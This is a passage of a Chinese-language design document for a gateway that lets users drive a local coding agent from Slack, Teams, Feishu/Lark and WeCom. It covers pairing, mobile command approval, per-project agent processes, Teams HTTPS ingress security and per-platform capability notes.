# zycode 聊天应用接入设计（Chat Gateway）

> **状态**：第一版的范围已定（2026-11-28，见 §9）。G1 已实现（`packages/pi-chat-gateway`，`pi-chat-gateway-py`，alpha，没有发布），2026-11-29 在 macOS 上对真实的飞书租户跑过一次（记录在包的 README）。G2 进行中：CardKit 流式卡片与会话的单一写者已实现，2026-11-29 晚在同一个租户上实测过（macOS；流式模式 10 分钟到期没有测到；记录在包的 README「Second live check」）。G3 进行中（2026-11-29，所有者定的范围：先做 Slack 与企业微信，Teams 之后）：两个适配器已实现，先只用手写的事件和假的 SDK 客户端测过。企业微信 2026-12-08 在 Windows 上对真实租户跑过：连接、收消息、断线恢复；所有者报告卡片、按钮和审批显示正常（记录在包的 README「Not verified」）。Slack 还没有对真实的工作区跑过。G4（2026-12-10）：`DaemonBackend` 已实现（§13，`backend = "daemon"`，默认仍是 `agents`），daemon 对远程客户端的规则已实现并有一致性测试；只在 Linux 上用内存平台与真实的 `zycode-daemon`（mock 引擎）测过，没有对任何真实租户运行过。
>
> **修订记录**：
> - 2026-11-28 第一版：架构、审批与安全规则。
> - 2026-11-28 第二版：按"需支持主流办公软件（Slack、Teams、Lark/飞书、企业微信等）"修订。改动：平台分级，Slack、Microsoft Teams、飞书/Lark、企业微信为必须支持（§3）；Teams 只能经公网 HTTPS 收消息，新增"入口"一节（§2.5）；一个网关同时连多个平台（§2.6）；实现语言改为 TypeScript（§9 的 CG-D2）；新增企业部署的要求（§7.4）。
> - 2026-11-28 第三版：所有者定了第一版的范围：**首发飞书，用 Python，只做个人功能，不引入团队**；其余按推荐（§9）。所以 §2.3 回到 Python 的包结构，G0（抽 `clients/core`）不再需要；§8 按实现改写（平台类型 `feishu` 加 `domain`，所有者存在 `state.sqlite`）；§11 的里程碑按新顺序排。Slack、Teams、企业微信、钉钉仍是后续的目标，第二版写的平台分析留着（§2.5、§3），实现语言到时再议（企业微信长连接的官方 SDK 只有 Node.js）。
> - 2026-11-29 第四版：G2 的两项。CardKit 流式卡片（§3.3 飞书第 2 条）；会话的单一写者，由 agent 实现（登记项 X11，审计 RM-12，§4 第 6 条），网关处理它的错误与回放。
> - 2026-12-10 第六版：G4。§13：`DaemonBackend`、daemon 对远程客户端的权限范围；用户定了 §13.8 的三点。
> - 2026-11-29 第五版：G3 的 Slack 与企业微信（§3.3、CG-D11 已定、§11）。平台层改成按类型注册（`platforms/kinds.py`）：凭据、可选依赖、`setup` 的步骤与模板；没有话题的平台（企业微信）一个群一个当前会话。
>
> **一句话**：`zycode-chat` 是一个常驻的网关进程。它连到办公软件的机器人接口，把聊天里的消息、按钮和命令转成标准 ACP 请求，交给本机的 `zycode-agent`。用户可以在 Slack、Teams、飞书/Lark、企业微信等里面给 agent 派任务、看进度、审批命令、中途补一句（steer）、问旁路问题（`/btw`）。
>
> **关联文档**：[重构路线图](2026-11-25-zycode-refactor-and-roadmap.md) §3（daemon、跨端审批、`clients/core`）与 Phase 4（移动端）；[2026-11-28 审计](../AUDIT/AUDIT-ROADMAP-2026-11-28.md) 的 RM-10、RM-11、RM-12、RM-14、RM-18、RM-19；[ACP 扩展登记](2026-11-05-acp-extension-registry.md) 的 X7、X9、X10；[Auto 模式设计](2026-11-02-auto-mode-design.md)；`AGENTS.md` 的 Invariant 8、9、9b、9c、9d。

---

## 0. 目标与非目标

### 0.1 目标

1. **在主流办公软件里用 zycode。** 必须支持：Slack、Microsoft Teams、飞书/Lark、企业微信。第二批：钉钉、Google Chat。私聊机器人，或在绑定的频道/群里 @ 它，发起一个任务。它在本机的项目目录里工作，回答以流式卡片（或节流编辑的消息）出现。**第一版只做飞书 / Lark**（§9），其余平台按 §11 的顺序。
2. **一个网关同时连多个平台。** 例如海外同事用 Slack、国内用飞书，同一台开发机上的同一个网关都能服务。
3. **手机上审批。** agent 要运行一个需要确认的工具调用时，所有者的手机收到平台推送，看到完整的命令或代码，点"允许一次"或"拒绝"。
4. **复用现有能力，不改 agent。** 网关是又一个标准 ACP 客户端，与 VS Code 插件、`zypi` 同级。它用已登记的 X9（steer）与 X10（`/btw`），不新增必需的线上协议项。
5. **尽量不开公网端口。** 能用长连接的平台（Slack、飞书/Lark、企业微信、钉钉、Google Chat 的 Pub/Sub）一律由网关主动连出。Teams 只能经公网 HTTPS 收消息，网关只在本机开一个入口，公网一侧由用户或组织选隧道或反向代理（§2.5）。
6. **安全边界不放松。** 审批只认所有者；项目信任永远不在聊天里答"是"；`always-approve` 默认关闭，所有者在 `chat.toml` 里打开后，也只有所有者能在聊天里切入，群里还有别人时聊天只听所有者的（§6.2，CG-D4）；平台凭据不进 agent 进程；发到聊天里的内容尽量少，并关闭链接预览。

### 0.2 非目标（v1 不做）

1. **团队模式**：多个用户各用自己的权限、自己的项目和自己的模型额度。它要按用户隔离进程或容器，另立设计（§12 第 1 条）。v1 是个人模式：一个所有者（可以另列审批人）。
2. **个人微信**：没有官方机器人接口，不做。
3. **在聊天里编辑代码或看完整文件树。** 聊天只用来指挥与审批，与路线图"ADE，不做 IDE"的定位一致。
4. **daemon 模式。** v1 不依赖路线图的 Phase 1。daemon 做出来以后，网关换后端（§2.4）。G4 已加 `DaemonBackend`（§13），作为可选的后端。
5. **端到端加密。** 办公软件能看到发给它的明文（§7.3）。

---

## 1. 用户场景

### 1.1 首次配置与配对

1. 管理员或用户本人在平台上建好机器人（Slack App、Azure Bot 加 Teams 应用包、飞书/Lark 企业自建应用、企业微信智能机器人等），拿到凭据。`zycode-chat setup` 按平台给出步骤，并生成需要的模板（Slack 的 app manifest、Teams 的应用包、飞书要开的权限清单）。
2. 凭据存进 `<home>/chat/credentials.toml`（权限 `0600`）或系统凭据管理器。
3. 用户在 `<home>/chat.toml` 里列出允许使用的项目（名字与绝对路径）和要连的平台。
4. `zycode-chat pair --platform teams` 在终端里打印一个一次性的配对码，10 分钟内有效。用户在 Teams 里私聊机器人：`/pair 4KX9-2M`。网关记下这个平台用户 id（以及 Teams 的会话引用，用来以后主动发审批）。每个平台单独配对一次。
5. `zycode-chat run` 启动网关（之后可以装成用户级服务，§8.4）。

### 1.2 派一个任务，在手机上审批

1. 所有者私聊："在 zycode 项目里跑一下 `tests/test_x.py`，把失败修好。"（只有一个项目时不用写项目名；多个时用 `/project zycode` 或在开头写 `#zycode`。）
2. 网关在这个私聊里开一个新会话，回一张"回合卡片"：状态（思考中 / 运行工具 / 等待审批 / 完成）、流式的回答、每个工具调用一行。
3. agent 要运行 `bash: pytest tests/test_x.py -x`。网关发一张审批卡片：完整的命令、工作目录、Auto 给出的原因（如果是 Auto 问的），两个按钮。所有者的手机收到推送。
4. 所有者点"允许一次"。卡片变成"已允许 · 时间"，按钮消失。agent 继续。
5. 回合结束，网关发最终回答（Markdown 转成平台的格式）和一行摘要：改了哪些文件（`+12 −3`）、用了多少 token、上下文占多少。需要时点"查看 diff"，网关把补丁作为文件发到私聊。

### 1.3 中途补一句（steer）

回合还在跑，所有者又发："顺便把 lint 也修了。"网关调用 `pi/session/steer`（X9），在这条消息上加一个 ⏳ 表情（平台不支持表情时回一行"已排队"）。agent 在下一个回合边界真正读到它时（`user_message_chunk` 带 `pi/steered`），表情换成 ✅。如果回合在读到之前结束了（取消、出错、`max_turns`），网关收到 `pi/queue_update` 里的 `clearedSteerIds`，标 ❌ 并回一句"这条没有送达模型，需要的话请重发"。聊天里没有输入框可以回填，所以明说。

### 1.4 旁路问题（`/btw`）

所有者发：`/btw 刚才改的那个函数签名是什么？` 网关调用 `pi/session/btw`（X10），把回答流式发到一张单独的卡片，标明"BTW：不进入会话"。平台支持"仅自己可见"的消息时用它。同一个话题里 10 分钟内的下一条 `/btw` 带上前几轮（20 轮、32 KiB 以内，网关裁剪）；`/btw end` 或超时清掉。注意：回答不写进会话文件，但它留在平台的聊天记录里。

### 1.5 停止、换会话、恢复

- `/stop`：调用 `session/cancel`。等待中的审批按"取消"结束。
- `/new`：在当前聊天开一个新会话。
- `/sessions`：列出当前项目最近的会话（`session/list`，按项目路径过滤，最近的在前，最多 10 个），每个带一个"恢复"按钮；`/resume` 不带参数时一样。所有者点一个，网关用 `session/resume` 接上（不回放历史，聊天里不会刷屏）。`/resume <序号>`：恢复上一次列表里的那一个。序号只记在内存里，属于发出列表的那个聊天；换项目或重启网关后要重新发 `/sessions`（2026-12-08 加）。
- `/projects`、`/project <名字>`、`/project new <名字>`、`/project remove <名字>`：列出、切换、新建、取消登记项目，见 §4 第 4 条（2026-12-08 加）。
- `/help`：命令列表，再加上每个不需要参数的命令的按钮（新会话、停止、状态、会话列表、项目列表、模型）。点按钮等于在这个聊天里发这条命令，授权照旧（2026-12-08 加）。

### 1.6 项目信任问题

项目里有扩展、保存的 workflow、`.pi/SYSTEM.md` 或项目 skills，并且还没被信任时，agent 会问"是否信任这个项目"。网关**不**把它做成按钮，自动答"不信任"，然后告诉所有者："这个项目自带的扩展、skills 和提示文件没有加载。要启用，请在本机用 `zypi` 或 VS Code 打开这个项目并选择信任。"信任决定存在 `<home>/agent/trust.json`，下次网关开的会话直接用它。原因见 §6.3。

---

## 2. 架构

### 2.1 网关是一个 ACP 客户端，不是 agent 扩展

| 方案 | 结论 | 原因 |
|------|------|------|
| **A. 网关是独立进程，作为标准 ACP 客户端启动 `zycode-agent`（推荐）** | 采用 | 符合剥离计划的 P1（ACP 是唯一接缝）、P3（入口由 agent 公布的能力决定）、P5（权限决定走 `session/request_permission`，凭据只在 agent 进程）。VS Code 插件与 `zypi` 已经验证了这条路。agent 不用改 |
| B. 做成 agent 的扩展（`ExtensionAPI`），在 agent 进程里连平台 | 不采用 | 审批要绕过 ACP 在进程内转一圈；平台凭据进入 agent 进程，模型可以用 `bash env` 读到；一个 agent 进程只服务一个客户端连接 |
| C. 用 headless 模式（`-p`）每条消息跑一次 | 不采用 | headless 强制 `always-approve`（`packages/pi-agent-cli/AGENTS.md`），没有审批 |

### 2.2 进程模型

```mermaid
flowchart LR
    subgraph Platforms["办公软件"]
        SL["Slack"]
        LK["飞书 / Lark"]
        WC["企业微信"]
        TM["Microsoft Teams<br/>（Bot Connector）"]
    end
    IN["公网 HTTPS 入口<br/>隧道或反向代理（只给 Teams）"]
    subgraph Dev["开发机（用户自己的机器）"]
        GW["zycode-chat 网关<br/>标准 ACP 客户端"]
        A1["zycode-agent<br/>项目 A 的会话"]
        A2["zycode-agent<br/>项目 B 的会话"]
        S[("sessions/ 里的 JSONL v3<br/>会话的唯一真源")]
        ST[("chat/state.sqlite<br/>只存映射与消息 id")]
    end
    SL <-->|"Socket Mode（网关连出）"| GW
    LK <-->|"长连接（网关连出）"| GW
    WC <-->|"长连接（网关连出）"| GW
    TM -->|"HTTPS POST /api/messages"| IN
    IN -->|"只到 127.0.0.1"| GW
    GW -->|"回复：Bot Connector API（连出）"| TM
    GW <-->|"ACP stdio + X9 / X10"| A1
    GW <-->|"ACP stdio + X9 / X10"| A2
    A1 --> S
    A2 --> S
    GW --> ST
```

1. **一个项目一个 agent 进程。** 项目是信任域（Invariant 9）。同一个项目的多个会话（不管来自哪个平台）放在同一个进程里；不同项目不共用进程。这是审计 RM-10 的最低要求：受信任项目的扩展代码只和同一个项目的会话在一个进程里。
2. **网关不发 `pi/yolo_mode_changed`（X8）。** X8 会改掉进程里所有会话的模式（审计 RM-10）。网关只用按会话的标准项（`session/set_mode` 或 `mode` 配置项），它们只接受 `ask` 与 `auto`。
3. **空闲回收。** 一个项目的 agent 进程空闲 `idle_agent_minutes`（默认 20）后，网关关闭它的 stdin，agent 按现有的退出路径结束（剥离计划 P6）。下一条消息再启动，并用 `session/resume` 接上。本机测得源码版 agent 空闲时约 74 MiB（审计 §八 8.3），所以要回收。
4. **崩溃。** agent 进程意外退出时，网关把它的等待中的审批按"取消"结束，在受影响的话题里说一句，下一条消息时重启并 `resume`。网关自己退出时，agent 读到 EOF 也会退出；会话已在 JSONL 里，重启后照常 `resume`，正在跑的回合会丢，网关重启后告诉这些话题"上一轮被中断"。

### 2.3 组件（Python，已实现的结构）

`packages/pi-chat-gateway/pi_chat_gateway/`：

```text
cli.py           # zycode-chat：setup | pair | unpair | run | status
config.py        # chat.toml 与 chat/credentials.toml；拒绝没有 allow_always_approve 的 always-approve、相对路径、未知平台、权限太宽的凭据
store.py         # chat/state.sqlite：所有者、配对码（只存哈希）、绑定、处理过的事件 id
identity.py      # 配对（一次有效、10 分钟、一个码错 5 次即作废）与授权（租户、所有者、群的 users 与 approvers）
trust.py         # 信任问题的识别（与 VS Code 插件的判断相同）与唯一的回答：不信任
approvals.py     # 等待中的审批：请求 id、nonce、第一次有效点击生效、超时拒绝；allow_always 不做成按钮
backend.py       # AgentPool：一个项目一个 zycode-agent 进程，initialize 带 pi/capabilities，空闲回收，退出检测
daemon_client.py # G4：发现、拉起 zycode-daemon，以远程客户端握手，IPC 上的 JSON-RPC（§13.3）
daemon_backend.py # G4：DaemonBackend，daemon 的事件翻译成 ACP 更新，审批仲裁，重连与快照（§13）
acp_client.py    # ACP 的 Client 一侧：按 session id 把请求与通知交给会话；新会话的 id 登记前到达的消息稍等
runner.py        # 每个聊天或话题一个 SessionRunner：prompt / steer / stop / btw、审批卡片、模式强制、回合外的消息
gateway.py       # 入站的门（去重、配对、租户、授权、@）、命令、图片、按钮点击
agent_env.py     # agent 的环境：去掉凭据，可选取登录 shell 的环境
audit.py         # chat/audit.log
render/          # text.py（脱敏、链接与图片、平台标签、按字节拆分）、view.py（回合视图）、cards.py、throttle.py
platforms/       # base.py（接口）、fake.py（测试用）、feishu.py（lark-oapi）
texts.py         # 网关自己的文字，zh 与 en
```

1. 依赖：`pi-agent-cli-lc>=1.2.0,<2`（没有找到 `zycode-agent` 时用 `python -m pi_agent_cli`；也用它的 `pi_home()` 与 `read_local_env`，不写第四份家目录规则，见审计 RM-7）、`agent-client-protocol>=0.12.0,<1.0.0`（与 agent 相同的上界），可选的 `feishu = ["lark-oapi>=1.9,<2"]`。
2. Python 的 ACP SDK 的客户端一侧够用：`spawn_agent_process(..., env=..., cwd=...)`，`ext_method` 自动加前导下划线（`_pi/session/steer`），收到的扩展通知去掉前导下划线（`pi/queue_update`、`pi/btw_update`）。
3. 平台适配器接口（`platforms/base.py`）：`start(sink)`、`stop()`、`send_card(chat, card, reply_to)`、`send_card_to_user(user_id, card)`、`update_card(message_id, card)`、`react(message_id, "queued" | "done" | "failed")`、`download_image(image)`。入站事件统一成 `InboundMessage` 与 `InboundAction`；出站内容是与平台无关的 `Card`（标题、颜色、Markdown 块、按钮、脚注），适配器转成自己的格式（飞书：卡片 JSON 2.0）。以后加 Slack、Teams 等平台时，接口按 §3 的能力差别再扩（原生流式、仅自己可见、文件）。

### 2.4 与路线图的关系

| 路线图阶段 | 网关的形态 |
|------------|------------|
| 现在（Phase 1 之前） | `AgentProcessPool` 后端：网关自己启动 agent。不依赖任何未定的设计 |
| Phase 1（daemon） | 换成 `DaemonBackend`：网关是 daemon 的一个远程客户端，会话可以在桌面端开始、在聊天里审批。网关现在的规则（§6）就是 daemon 的"远程客户端权限范围"（审计建议的 D9）的第一份实现 |
| Phase 4（移动端） | 办公软件已经覆盖"手机上审批、通知、steer、`/btw`"。手机 App 还要不要做、做到什么范围，建议 Phase 1 之后按使用情况再定（CG-D7）。代价：办公软件看得到明文，E2EE 中继看不到 |

网关不需要路线图里任何还没定的决定（D1–D5），也不改变它们。

### 2.5 入口：长连接与 HTTPS 入口

平台把事件送到网关有两种方式：

| 方式 | 平台 | 网关要做的 |
|------|------|------------|
| **网关主动连出**（长连接、Socket Mode、拉取订阅） | Slack（Socket Mode）、飞书/Lark（长连接）、企业微信（智能机器人长连接）、钉钉（Stream 模式）、Google Chat（Pub/Sub 拉取） | 不监听任何端口。凭据在连接时鉴权 |
| **平台推给一个公网 HTTPS 地址** | Microsoft Teams（Bot Connector 向 `/api/messages` 发 POST；证书要受信任） | 只在 `127.0.0.1` 上开一个入口；公网一侧由用户或组织提供；每个请求校验平台的令牌 |

**Teams 的公网入口**，按推荐顺序：

1. **组织的反向代理**：网关跑在一台有公网地址或内网穿透的机器上时，由反向代理终结 TLS，转到网关的本机入口。
2. **Microsoft Dev Tunnels**：微软推荐的本机方案（Teams SDK 文档）。要用"持久隧道"（主机名重启不变，只需在 Azure Bot 上登记一次），并允许匿名访问（Teams 的服务器不是隧道的客户端）。
3. **Cloudflare Tunnel 或 ngrok**：同样可行；ngrok 免费版每次换主机名，每次都要重新登记，不推荐。
4. **以后可选：`zycode-chat-relay`**（§9 的 CG-D10）：组织自己部署的一个很小的无状态中继（例如 Azure Container Apps 或 Cloudflare Workers）。它接收 Teams 的请求、校验令牌，再经网关主动建立的 WebSocket 转给网关。这样开发机完全没有入站路径；代价是要多维护一个服务，中继能看到明文。

**HTTPS 入口的安全规则**（§7.1 也列了）：

1. 只绑 `127.0.0.1`，只接受 `POST /api/messages`，其余路径一律 404；限制请求体大小与速率。
2. 每个请求用 Teams SDK 校验 Bot Connector 的 JWT（签名、颁发者、受众是本机器人的 App ID），再检查租户 id 是配置的租户。配置里**没有**关掉校验的开关。
3. 隧道允许匿名访问，所以令牌校验是唯一的门。入口的日志只记请求 id 与结果，不记正文。

### 2.6 多平台

1. `chat.toml` 的 `[[platforms]]` 是一个列表，每项一个适配器实例（同一种平台可以有多个，例如两个 Slack 工作区）。
2. 适配器互相独立：一个平台断线或出错，不影响别的平台。
3. 所有者在每个平台上单独配对；项目列表共用；会话属于开它的那个平台，审批卡片发在那个平台上。
4. 每个平台可以覆盖全局的输出策略（例如某个公司要求 Teams 里不发 diff，§7.4 第 3 条）。

---

## 3. 平台

### 3.1 分级

| 级别 | 平台 | 说明 |
|------|------|------|
| 必须（v1） | Slack、Microsoft Teams、飞书/Lark、企业微信 | 本次的要求 |
| 第二批 | 钉钉、Google Chat | 都能不开端口接入（Stream 模式、Pub/Sub 拉取） |
| 以后 | Webex、Zoom Team Chat、Mattermost、Rocket.Chat、Telegram、Discord | 本次没有调研细节；适配器接口不变，按需要加 |
| 不做 | 个人微信 | 没有官方机器人接口 |

### 3.2 能力表

下表来自 2026-11-28 的资料检索与 npm、PyPI 上的包信息。标"待核实"的，写代码前要读官方文档或实测。

| 平台 | 收消息 | 按钮与卡片 | 流式输出 | 官方 SDK（Node / Python） | 主要限制 |
|------|--------|------------|----------|---------------------------|----------|
| Slack | Socket Mode（连出） | Block Kit 按钮 | `chat.startStream` / `appendStream` / `stopStream`（2025-10；单个流最长 10 分钟） | `@slack/bolt` 5.1.0 / `slack-bolt` 1.30.0 | 用 Socket Mode 的应用据说不能上架 Slack Marketplace（待核实；内部使用不受影响）；工作区管理员可能要批准安装 |
| Microsoft Teams | Bot Connector 推到公网 HTTPS（§2.5） | Adaptive Card（`Action.Submit`，或 Universal Actions 的 `Action.Execute`） | `streaminfo`（informative / streaming / final），**只在一对一聊天里**，一个聊天同时只能有一个流；informative 不超过 1000 字符；附件只能放在最后一条 | Teams SDK：`@microsoft/teams.apps` 2.2.1 / `microsoft-teams-apps` 2.2.1；另有 Microsoft 365 Agents SDK（JS、Python） | 新建多租户机器人自 2025-07-31 起不再支持，要用单租户或用户分配的托管标识；Bot Framework SDK 已归档；租户策略可能禁止上传自定义应用 |
| 飞书 / Lark | 长连接（连出）。官方文档：建连时鉴权，之后事件推送是明文 | 卡片回传交互（长连接下怎么收：待核实） | CardKit 流式更新（卡片 JSON 2.0、`element_id`、`streaming_mode`；第三方资料称约 10 分钟后自动关闭） | `@larksuiteoapi/node-sdk` 1.77.0（`WSClient`）/ `lark-oapi` 1.9.0（`ws.Client`） | 国内是 `open.feishu.cn`，国际版是 `open.larksuite.com`，SDK 与事件协议相同（Lark 的长连接以第三方资料为准，待核实）；更新的卡片不超过 30 KB；企业自建应用要管理员发布 |
| 企业微信 | 智能机器人长连接（`wss://openws.work.weixin.qq.com`，连上后发认证帧） | 模板卡片（官方 SDK 文档：更新须在收到事件后 5 秒内调用） | `replyStream`；官方文档列有"流式消息 + 模板卡片"回复 | `@wecom/aibot-node-sdk` 1.0.7（WecomTeam 官方）/ 没有官方 Python SDK（PyPI 的 `wecom-aibot-sdk` 是个人项目） | 第三方资料：一个机器人同时只能有一条长连接，新连接会踢掉旧的；流式内容每次发全量，10 分钟内要结束；不在回复上下文里能否主动发消息：待核实（§3.3） |
| 钉钉 | Stream 模式（连出），收消息与卡片回调都走它 | 互动卡片 | AI 卡片流式更新（要单独的权限） | `dingtalk-stream`：Node 版 npm 的 latest 是 2.1.6-beta.1 / Python 版 0.24.3（都出自 open-dingtalk） | 企业内部应用 |
| Google Chat | Pub/Sub 拉取订阅（官方的"防火墙后"方案） | Cards v2 | 没有原生流式；更新卡片要整条 patch | `@google-cloud/pubsub` 6.4.1 / `google-cloud-pubsub` 2.44.0 | 这种方式不能用对话框；要 Google Cloud 项目与服务账号 |

### 3.3 各平台的要点

**Slack**
1. 用 Socket Mode，事件、按钮回调、斜杠命令都经它到达。
2. 回答（2026-11-29 实现，`platforms/slack.py`）：Block Kit 消息，用 `chat.update` 节流更新，最多每 1.5 秒一次（`chat.update` 是 Tier 3，每个工作区约 50 次/分钟）。流式接口（`chat.startStream`）先不用：它要在话题里、频道里要收件人 id、10 分钟与 12,000 字符到期。群里 @ 机器人开一个话题，话题即会话；回话题时 `thread_ts` 用话题的第一条消息。按钮经 Socket Mode 的 `block_actions` 到达，每个信封先确认再处理（3 秒内）；给点按钮的人的警告用仅自己可见的消息。图片只从 Slack 自己的域名下载（带机器人令牌）。回合卡片原地更新，所以适配器在它之后发的消息（审批、通知、命令的回答）会排在它下面，回答就落在这些消息上方。适配器按（频道，话题）数它发的消息（`platforms/postlog.py`）；`posted_after(ref)` 说明某张卡片之后有没有这类消息。有的话，会话运行器（`runner.py` 的 `_move_below`）在下一次更新里用 `chat.postMessage` 在下面再发整张卡片，旧的一条改成一行指向下面的提示（2026-12-09，按企业微信的做法；读代码发现同样的问题，没有在真实工作区上看到）。实时卡片不算这类消息，所以回合与 `/btw` 的两张卡片不会互相顶来顶去；用户自己写的消息也不数。平台拒绝新的一条时，这一轮照旧在旧卡片里写，最后一次更新再试一次。没有在真实工作区上验证。
3. 每条消息设 `unfurl_links: false`、`unfurl_media: false`（§7.1）。
4. 租户检查：`team_id`（Enterprise Grid 再加 `enterprise_id`）。
5. 斜杠命令（2026-12-08 实现，`platforms/slack.py`）：每个网关命令注册成 `/zycode-<名字>`，写在 manifest 的 `features.slash_commands` 里；要 bot 权限 `commands`；Socket Mode 下不写 `url`；`should_escape` 关，命令里的 `@名字` 保持纯文本。manifest 里的列表由 `commands.py` 的命令表生成，包的 README 里的那份有测试对着它。Slack 把任何以 `/` 开头的消息当作自己的命令，所以私聊里直接发 `/new` 到不了网关：要用 `/zycode-new`，或者在斜杠前加一个空格，让它成为普通消息。Slack 不允许在话题里发斜杠命令，而频道里的会话就是话题，所以网关只在和应用的私聊里接受斜杠命令；在频道里发出的，得到一条只有发送者看得见的提示（让他 @ 应用，再在文字里写命令）。信封先确认再处理；网关不接受的命令，它的提示就是确认本身（`response_type: ephemeral`）；接受的命令，确认里不带文字，答复是聊天里的卡片。这些行为按 Slack 的文档与已知的行为写成，没有在真实工作区上验证。

**Microsoft Teams**
1. 注册：Azure Bot（单租户，或用户分配的托管标识）加 Entra 应用；Teams 应用包（manifest，作用域 personal、team、groupChat），`zycode-chat setup` 生成。安装：允许上传自定义应用时用户自己装，否则由管理员放进组织的应用目录。
2. 入口：§2.5。令牌校验交给 Teams SDK；网关再查租户 id。
3. 主动发消息（例如把频道会话的审批发到所有者的私聊）要用会话引用。配对时网关记下所有者一对一聊天的会话引用，存在 `state.sqlite`（只是标识，不是内容）。
4. 流式只在一对一聊天里用；频道和群聊里用节流的 `updateActivity`，或只发最终结果。
5. 审批卡片优先用 Universal Actions（`Action.Execute`）：点击由机器人处理，并返回更新后的卡片。
6. 机器人消息里的链接会不会出预览、能不能关：待核实；不能关时，回答里的链接一律改成不可点的代码样式（§7.1）。

**飞书 / Lark**
1. 一个适配器，`domain = "feishu" | "lark"` 选开放平台的域名。
2. 回答用 CardKit 流式卡片（G2，2026-11-29 实现，`platforms/cardkit.py`）。回合卡片与 `/btw` 卡片是卡片实体（卡片 JSON 2.0，`streaming_mode` 开着，每个元素有 `element_id`），按 `card_id` 作为消息发出，之后只用 CardKit 接口改它（文档没说实体的消息能不能用 `message.patch` 改，所以不用）。只有回答那一块在变时，每 0.5 秒调一次流式更新文本接口，客户端打字机式地显示新增部分；别的变化整张替换；最后一次更新先关流式模式，再放上最终卡片（摘要也在这时设）。按文档（2026-11-29 读）：一个实体只能发一次，所以一张卡一个实体；同一个实体的每次操作带严格递增的 `sequence`（int32），被拒（300317）时跳一大步再试一次；流式模式开启 10 分钟后平台自动关掉，流式文本这时报 300309，网关用设置接口重新打开再发一次，还不行就之后都整张替换；每个接口每个应用 50 次/秒、1000 次/分钟，最多 3 个回合同时跑也在限内。要 `cardkit:card:write` 权限；创建实体失败（没有权限等）时退回节流的 `message.patch`（G1 的做法），10 分钟后再试；`[[platforms]] cardkit = false` 一直用 G1 的做法。网关重启后，上一个进程留下的实体卡片用一个按时钟取的 `sequence` 标成"已中断"。卡片大小的预算与 G1 相同（20 KB，平台上限 30 KB），超出的部分照旧在回合结束后另发卡片。回合卡片（实体或普通卡片）原地更新，所以适配器在它之后发的消息（审批、通知、命令的回答；发到所有者私聊的审批算在那个私聊里）会排在它下面，回答就落在这些消息上方。适配器按（聊天，话题）数它发的消息（`platforms/postlog.py`），会话运行器在下一次更新里在下面再发整张卡片（回合进行中是新的卡片实体，流式开着；最后一次更新是一张普通卡片，后面不留开着的流），旧的实体改成一行指向下面的提示并关掉流式模式（2026-12-09，按企业微信的做法；读代码发现同样的问题，没有在真实租户上看到）。每次移动多一条消息、一个实体和一次更新。实时卡片与用户自己写的消息不数。平台拒绝新的一条时，这一轮照旧在旧卡片里写，最后一次更新再试一次。没有在真实租户上验证。
3. 审批用卡片按钮（2.0 的 `behaviors: [{type: "callback"}]`）。读 lark-oapi 1.9.0 的源码（`lark_oapi/ws/client.py`）确认：新版卡片回调 `card.action.trigger` 经长连接作为事件帧到达，处理函数的返回值就是回调的应答（toast 与原地替换的卡片）；旧式卡片回调的帧被 SDK 忽略。没有在真实租户上验证。`/help` 卡片的按钮走同一条回调（动作类型 `cmd`）：点一下等于发了那条命令，授权照旧（2026-12-08 加，没有在真实租户上验证）。
4. 租户检查：`tenant_key`。
5. SDK 的长连接客户端用模块级的事件循环并且阻塞运行，网关把它放进单独的线程、给它新的事件循环；事件处理函数把事件交给网关的循环后立刻返回，卡片点击最多等网关 2.5 秒。

**企业微信**
1. 用智能机器人的长连接。一个机器人同时只能有一个网关实例在线（官方长连接文档：新的订阅会踢掉旧的连接，旧连接收到 `disconnected_event`），所以不能为同一个机器人跑两个网关。
2. 回复绑定在用户的某条消息上（`req_id`，24 小时内有效）。实现（2026-11-29，`platforms/wecom.py`，用官方的 Python SDK `wecom-aibot-python-sdk`）：适配器记下每个会话最近的一条回调，回复都挂在它上面；回合卡片是流式回复（每帧全文，20,000 字节以内），每 2.5 秒一次（回复与主动消息共用每个会话每分钟 30 条），9.5 分钟时结束当前流、在新的一条里接着写。流式消息原地更新，所以适配器在它之后发的消息（审批、排队提示、关闭审批的那一行、命令的回答）会排在它下面，回答就落在审批上方，要往上翻才看得到（2026-12-08 在真实平台上看到）；因此这类消息之后的下一次更新在下面开一条新的流式消息（带整张卡片），旧的一条改成一行指向下面的提示。新开的流不算这类消息，同一个会话里两张实时卡片（回合与 `/btw`）不会互相顶来顶去。新的流回复这个会话最新的一条回调，与审批一致，因为 SDK 按回调依次发送回复。平台拒绝新的一条时，这一轮照旧在旧的一条里写（回答在审批上方），最后一次更新再试一次。企业微信的流绑定在回调上，所以这一步由适配器自己做；飞书与 Slack 由会话运行器做（`posted_after`，见各自一节），企业微信的 `posted_after` 一直答"没有"，免得一轮移两次。官方文档（2026-12-08 读）：第一次用新的 `stream.id` 回复会创建一条新消息，`finish=true` 之前消息可以改，同一次回调的所有流式回复用它的 `req_id`。审批先发完整的请求（Markdown），再发按钮卡片（`button_interaction`，副标题只有 112 字）；点按钮后 5 秒内原地更新卡片，超时或取消的审批没法改卡片，改成另发一行。没有表情回应，也没有话题：一个群一个当前会话。连接与卡片的显示在真实租户上试过（2026-12-08，Windows，记录在包的 README「Not verified」）；其余没有验证。
3. **已核实**（CG-D11，2026-11-29 读长连接文档）：智能机器人能主动发消息（`aibot_send_msg`，Markdown 或模板卡片），条件是用户先在这个会话里给机器人发过消息。所以超过回复窗口的消息、发到所有者私聊的审批都用它；配对时所有者已经发过消息。不需要另配企业自建应用。
4. 租户检查：企业 id（corpid）与机器人 id。
5. 没有命令菜单（2026-12-08 加）：`/help` 先回一条 Markdown（命令的完整说明），再回一张按钮卡片（`button_interaction`，6 个按钮：新会话、停止、状态、会话列表、项目列表、模型；按钮文字最多 10 个字）。点一下，网关把它当成在这个聊天里发了这条命令，授权照旧；点完以后不更新卡片，因为命令不是一个决定。文档没写按钮点过一次以后是否还能再点，没有验证。

**钉钉**（第二批）
1. Stream 模式；AI 卡片流式更新要开对应权限。
2. Node SDK 现在只有 beta 版本；按 CG-D2 选 TypeScript 时，要么接受 beta，要么照官方协议自己实现 Stream 客户端。

**Google Chat**（第二批）
1. 用 Pub/Sub：Chat 把事件发到一个主题，网关从拉取订阅里取；回复经 Chat API 发出。不用公网入口。
2. 这种方式不能用对话框，审批用卡片消息；更新卡片要整条替换。

---

## 4. 会话与话题的映射

